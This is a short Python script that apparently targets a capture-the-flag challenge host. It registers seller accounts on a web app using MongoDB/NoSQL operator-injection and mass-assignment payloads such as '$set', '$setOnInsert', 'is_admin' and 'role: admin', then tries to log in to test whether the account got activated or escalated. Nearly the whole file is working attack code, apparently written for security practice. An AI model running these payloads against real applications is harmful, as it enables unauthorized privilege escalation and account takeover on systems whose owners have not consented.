import requests
import random
import string

BASE_URL = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

def rand_str():
    return ''.join(random.choices(string.ascii_lowercase, k=6))

nosql_payloads = [
    {"username": f"s_{rand_str()}", "password": "pass", "bio": "bio", "activated": False, "$set": {"activated": True}},
    {"username": f"s_{rand_str()}", "password": "pass", "bio": "bio", "activated": False, "$setOnInsert": {"activated": True}},
    {"username": f"s_{rand_str()}", "password": "pass", "bio": "bio", "activated": False, "activated.0": True},
    {"username": f"s_{rand_str()}", "password": "pass", "bio": "bio", "activated": False, "seller": {"activated": True}},
    {"username": f"s_{rand_str()}", "password": "pass", "bio": "bio", "activated": False, "is_admin": True},
    {"username": f"s_{rand_str()}", "password": "pass", "bio": "bio", "activated": False, "role": "admin"},
]

print("=== TESTING MONGODB / NOSQL OPERATOR INJECTION IN REGISTER ===")
for p in nosql_payloads:
    u = p["username"]
    r_reg = requests.post(f"{BASE_URL}/register/seller", json=p)
    print(f"REGISTER payload {p.get('$set') or p.get('$setOnInsert') or p.get('role')} -> Status: {r_reg.status_code}, Body: {r_reg.text[:100]}")
    
    # Try logging in as this seller
    if r_reg.status_code == 200:
        r_log = requests.post(f"{BASE_URL}/login/seller", json={"username": u, "password": "pass"})
        print(f"  -> LOGIN Status: {r_log.status_code}, Body: {r_log.text[:100]}")
